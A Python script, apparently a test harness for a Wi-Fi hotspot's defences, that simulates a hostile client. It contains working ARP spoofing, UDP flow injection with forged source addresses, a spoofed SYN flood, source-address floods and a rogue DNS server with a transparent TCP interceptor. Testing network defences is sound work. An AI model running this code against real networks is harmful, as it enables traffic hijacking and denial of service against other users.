"""What a stranger on the hotspot may try, and a stand-in for another extension that takes over names and TCP.

names                  400 questions in 2 s to the router: how many are answered
arp ADDR               says five times to everybody that ADDR is at this card
port67 ADDR            a datagram to an internet server on the DHCP port
steal ADDR PORT DEST   sends into another device's running UDP flow, from its address and port
hold PORT DEST         that flow: a stream of small datagrams from DEST
syns SECONDS ROUTER    asks for web pages with 2000 packets a second, from 40 cards that nobody has
invent FIRST COUNT ROUTER   the devices of crowd.uc each send from 60 addresses they have made up; ROUTER: its card
other                  a name server on 1053 (every name is 198.18.0.5) and a transparent TCP server on 1602
"""
import select
import socket
import struct
import sys
import threading
import time


def datagrams(timeout, *bind):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    if bind:
        s.bind(bind)
    return s


def count(s, most=10**9):
    n = 0
    try:
        while n < most:
            s.recv(999)
            n += 1
    except OSError:
        pass
    return n


def names():
    s, n = datagrams(1), 0
    for i in range(400):
        name = b'\x03a%02x\0\0\1\0\1' % (i & 255)
        s.sendto(struct.pack('>H', i) + bytes.fromhex('01000001000000000000') + name, ('192.168.77.1', 53))
        time.sleep(0.005)
        while select.select([s], [], [], 0)[0]:
            s.recv(999)
            n += 1
    print('answers', n + count(s), 'of 400')


def arp(address):
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    s.bind(('wl0', 0x806))
    own = s.getsockname()[4]
    for target in ('192.168.77.200', address):
        body = struct.pack('>HHBBH', 1, 0x800, 6, 4, 2) + own + socket.inet_aton(address) + b'\xff' * 6 + socket.inet_aton(target)
        for _ in range(5):
            s.send(b'\xff' * 6 + own + b'\x08\x06' + body)


def port67(address):
    s = datagrams(1)
    s.sendto(b'x', (address, 67))
    print('answer' if count(s, 1) else 'nothing')


def steal(address, port, dest):
    s = datagrams(2, address, int(port))
    for _ in range(50):
        s.sendto(b'hi', (dest, 5000))
    print(count(s), 'answers back')


def hold(port, dest):
    s = datagrams(3, '0.0.0.0', int(port))
    s.sendto(b'stream', (dest, 5000))
    print(count(s, 60), 'of the stream')


def frame(router, card, address, protocol, body):
    def add(data):
        total = sum(struct.unpack('!%dH' % (len(data) // 2), data))
        while total >> 16:
            total = (total & 65535) + (total >> 16)
        return struct.pack('!H', ~total & 65535)
    head = struct.pack('!BBHHHBBH4s4s', 0x45, 0, 20 + len(body), 0, 0, 64, protocol, 0, bytes(address), socket.inet_aton('203.0.113.10'))
    return router + bytes(card) + b'\x08\x00' + head[:10] + add(head) + head[12:] + body


def wire():
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    s.bind(('wl0', 0x800))
    return s


def syns(seconds, router):
    s, router, n, start = wire(), bytes.fromhex(router.replace(':', '')), 0, time.time()
    while (passed := time.time() - start) < float(seconds):
        while n < passed * 2000:
            card = n % 40
            tcp = struct.pack('!HHIIBBHHH', 1024 + n // 40 % 60000, 80, n, 0, 0x50, 2, 1000, 0, 0)
            s.send(frame(router, [0x4e, 0, 0, 9, 0, card], [192, 168, 77, 100 + card], 6, tcp))
            n += 1
        time.sleep(0.005)
    print(n, 'sent')


def invent(first, count, router):
    s, router = wire(), bytes.fromhex(router.replace(':', ''))
    for i in range(int(first), int(first) + int(count)):
        for k in range(60):
            s.send(frame(router, [0x4e, 0, 0, 1, i >> 8, i & 255], [10, 77, i & 255, k + 1], 17, struct.pack('!HHHH', 5000, 5000, 9, 0) + b'x'))


def other():
    def tcp():
        s = socket.socket()
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.setsockopt(socket.SOL_IP, 19, 1)      # IP_TRANSPARENT
        s.bind(('0.0.0.0', 1602))
        s.listen(50)
        while True:
            c = s.accept()[0]
            c.recv(2000)
            body = b'via the other extension'
            c.sendall(b'HTTP/1.1 299 Other\r\nContent-Length: %d\r\nConnection: close\r\n\r\n' % len(body) + body)
            c.close()
    threading.Thread(target=tcp, daemon=True).start()
    s = datagrams(None, '0.0.0.0', 1053)
    while True:
        query, asker = s.recvfrom(1500)
        i = 12
        while query[i]:
            i += query[i] + 1
        data = bytes([198, 18, 0, 5]) if query[i + 2] == 1 else b''
        head = query[:2] + b'\x81\x80\0\1' + (b'\0\1' if data else b'\0\0') + b'\0\0\0\0' + query[12:i + 5]
        s.sendto(head + (b'\xc0\x0c\0\1\0\1\0\0\0\1\0\4' + data if data else b''), asker)


globals()[sys.argv[1]](*sys.argv[2:])
